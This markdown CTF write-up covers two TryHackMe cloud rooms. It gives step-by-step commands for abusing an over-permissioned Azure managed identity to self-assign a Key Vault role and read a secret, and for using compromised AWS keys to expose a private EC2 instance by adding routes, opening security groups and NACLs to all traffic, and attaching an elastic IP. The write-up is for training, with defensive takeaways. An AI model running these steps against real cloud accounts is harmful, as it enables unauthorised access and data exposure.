---
tags:
  - CTF
  - TryHackMe
  - writeup
  - aws
  - azure
  - cloud
  - iam
  - keyvault
  - managed-identity
  - network-security
  - rbac
  - vpc
  - cloud-security
  - aws-networking
difficulty: Easy-Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}
---

# Azure Eyes Wide Shut — TryHackMe

# Azure: Eyes Wide Shut — Room Writeup

**Platform:** TryHackMe **Difficulty:** Medium **Category:** Cloud Security / Azure **Tags:** #azure #cloud #managed-identity #rbac #keyvault

## Summary
A compromised password (`WhereIsMyMind$#@!`) is discovered during recon. The goal is to enumerate and exploit Azure resources to retrieve a flag stored in a Key Vault.


---

## Lessons Learned

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**Cloud enumeration** — start with identity and permissions. Even Reader access can reveal sensitive configurations and attack paths.

## Tools Used

- Azure CLI (`az`)
- SSH
- curl
- JWT decoder

## Attack Chain

### 1. Initial Access — SSH into Linux VM

bash

```bash
ssh azureuser@<VM_PUBLIC_IP>
# Password: WhereIsMyMind$#@!
```

### 2. Install Azure CLI & Authenticate as Managed Identity

bash

```bash
curl -sL https://aka.ms/InstallAzureCLIDeb | sudo bash
az login --identity
```

The VM has a **system-assigned managed identity** which authenticates automatically via the Instance Metadata Service (IMDS).

> [!tip] az login --identity
> On any Azure VM, try `az login --identity` before anything else. If a managed identity is attached, you get authenticated to the Azure control plane instantly — no credentials needed.

### 3. Enumerate the Tenant

bash

```bash
az group list -o table
az resource list -g <resource-group> -o table
az vm identity show -g <rg> -n LinuxVM
```

**Key findings:**

- Resource group: `rg-XXXXXXXX`
- Key Vault: `akv-XXXXXXXX`
- Managed Identity Principal ID noted

### 4. Identify the Misconfiguration

bash

```bash
az role assignment list \
  --scope /subscriptions/<subId>/resourceGroups/<rg>/providers/Microsoft.KeyVault/vaults/<kv> \
  --include-inherited -o json
```

**Finding:** The VM's managed identity has **Owner** role on the resource group — far more than needed to read a single secret.

> [!important] Owner = Full Privilege Escalation
> Owner role at any scope lets you assign arbitrary roles to yourself. This is equivalent to domain admin in Azure terms — always check for Owner grants on managed identities.

### 5. Exploit — Self-Assign Key Vault Role

Because Owner can assign roles, the managed identity assigns itself `Key Vault Secrets User`:

bash

```bash
az role assignment create \
  --assignee <MI-principal-id> \
  --role "Key Vault Secrets User" \
  --scope /subscriptions/<subId>/resourceGroups/<rg>/providers/Microsoft.KeyVault/vaults/<kv>
```

### 6. Read the Flag

bash

````bash
KV_TOKEN=$(az account get-access-token --resource https://vault.azure.net --query accessToken -o tsv)

curl -s -H "Authorization: Bearer $KV_TOKEN" \
  "https://<kv>.vault.azure.net/secrets/flag?api-version=7.4" \
  | python3 -m json.tool
```

**Flag:** `THM{XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}`

## Misconfiguration Answer
**Over-permissioned managed identities**

## Key Takeaways
- Managed identities should follow **least privilege** — scoped only to the specific resource and role needed
- **Owner** at the resource group level allows role self-assignment, enabling full privilege escalation
- The IMDS endpoint (`http://169.254.169.254/`) is always available inside Azure VMs and provides tokens for any assigned identity
- Even without Graph API access, Azure management plane enumeration can reveal critical misconfigurations
- `az role assignment list --include-inherited` is essential — assignments at parent scopes propagate down

> [!warning] Don't Forget --include-inherited
> Without `--include-inherited`, `az role assignment list` only shows direct assignments at the queried scope. Inherited assignments from parent resource groups or subscriptions will be invisible — and those are often the most dangerous.

## MITRE ATT&CK Mapping
- T1078.004 — Valid Accounts: Cloud Accounts
- T1552.005 — Unsecured Credentials: Cloud Instance Metadata API
- T1548 — Abuse Elevation Control Mechanism

---

# AWS VPC: Data Exfiltration — Room Writeup

**Platform:** TryHackMe
**Difficulty:** Easy-Medium
**Category:** Cloud Security / AWS Networking
**Tags:** #aws #vpc #network-security #cloud #iam

## Summary
Compromised AWS credentials for a network engineer are discovered. The goal is to reconfigure VPC networking to expose a private EC2 instance (Engineering Wiki) running on port 80 and retrieve the secret weapon name.

## Credentials
```
Access Key ID: <redacted>
Secret Access Key: <redacted>
````

## Tools Used

- AWS CLI

## Network Architecture (Enumerated)

|Resource|ID|Notes|
|---|---|---|
|VPC|`vpc-07bf62b9b48790f3d`|10.100.0.0/21|
|Target Instance|`i-07ca0855dd1b8dcdb`|Engineering Wiki, 10.100.2.177|
|Private Subnet|`subnet-0864b8269254b1010`|10.100.2.0/23, no public IP|
|Internet Gateway|`igw-09f5e47282620d711`|VPC-Capstone-IGW|
|Private Route Table|`rtb-043f11ce9706c96c4`|VPC-Capstone-PrivateRouteTable|
|NACL|`acl-00321e04b053c9020`|VPC-Capstone Private Subnet NACL|
|Security Group|`sg-0d3b0a5c5d1768c80`|Engineering Wiki Security Group|

## Attack Chain

### 1. Configure AWS CLI

bash

```bash
aws configure
# Enter access key, secret key, region us-east-1
aws sts get-caller-identity
```

### 2. Enumerate the Environment

bash

```bash
aws ec2 describe-instances \
  --filters "Name=tag:Name,Values=*Engineering*" \
  --query "Reservations[].Instances[].{ID:InstanceId,PrivateIP:PrivateIpAddress,PublicIP:PublicIpAddress,SG:SecurityGroups[0].GroupId,Subnet:SubnetId}" \
  --output table

aws ec2 describe-vpcs --output table
aws ec2 describe-subnets --output table
aws ec2 describe-route-tables --output table
aws ec2 describe-internet-gateways --output table
```

### 3. Add IGW Route to Private Subnet Route Table

The private subnet's route table had no internet route — only local VPC traffic.

bash

```bash
aws ec2 create-route \
  --route-table-id rtb-043f11ce9706c96c4 \
  --destination-cidr-block 0.0.0.0/0 \
  --gateway-id igw-09f5e47282620d711
```

### 4. Open the Security Group

bash

```bash
aws ec2 authorize-security-group-ingress \
  --protocol all \
  --port 0-65535 \
  --cidr 0.0.0.0/0 \
  --group-id sg-0d3b0a5c5d1768c80
```

### 5. Punch Through the NACL

NACLs are **stateless** — both ingress and egress rules required.

> [!warning] NACLs Need Both Directions
> Unlike security groups, NACLs are stateless. If you only add an ingress rule, return traffic is still blocked. Always create matching ingress AND egress allow rules.

bash

```bash
# Ingress
aws ec2 create-network-acl-entry \
  --cidr-block 0.0.0.0/0 \
  --ingress \
  --protocol -1 \
  --rule-action allow \
  --rule-number 1 \
  --network-acl-id acl-00321e04b053c9020

# Egress
aws ec2 create-network-acl-entry \
  --cidr-block 0.0.0.0/0 \
  --egress \
  --protocol -1 \
  --rule-action allow \
  --rule-number 1 \
  --network-acl-id acl-00321e04b053c9020
```

### 6. Allocate Elastic IP & Associate with Instance

bash

```bash
aws ec2 allocate-address --domain vpc
# Note AllocationId

aws ec2 associate-address \
  --instance-id i-07ca0855dd1b8dcdb \
  --allocation-id <AllocationId>
# Note PublicIp assigned
```

### 7. Retrieve the Flag

bash

```bash
curl http://<PublicIp>
```

**Secret Weapon:** `Illudium Q-36 Explosive Space Modulator`

## Key Takeaways

- **Route Tables, Security Groups, and NACLs** are independent layers — all three must allow traffic
- **Security Groups are stateful** — allow inbound and return traffic is automatic
- **NACLs are stateless** — explicit inbound AND outbound rules required
- A compromised **network engineer** account can completely re-expose a "private" subnet to the internet
- Principle of least privilege applies to IAM roles too — network engineers shouldn't need to modify NACLs and SGs simultaneously

## AWS Security Layers Cheatsheet

|Layer|Stateful?|Scope|Order|
|---|---|---|---|
|Security Group|✅ Yes|Instance level|Evaluated together|
|NACL|❌ No|Subnet level|Rule number order|
|Route Table|N/A|Subnet level|Most specific wins|

## MITRE ATT&CK Mapping

- T1078.004 — Valid Accounts: Cloud Accounts
- T1562.007 — Impair Defenses: Disable or Modify Cloud Firewall
- T1048 — Exfiltration Over Alternative Protocol

---

*TryHackMe — Azure Eyes Wide Shut | Pwned*
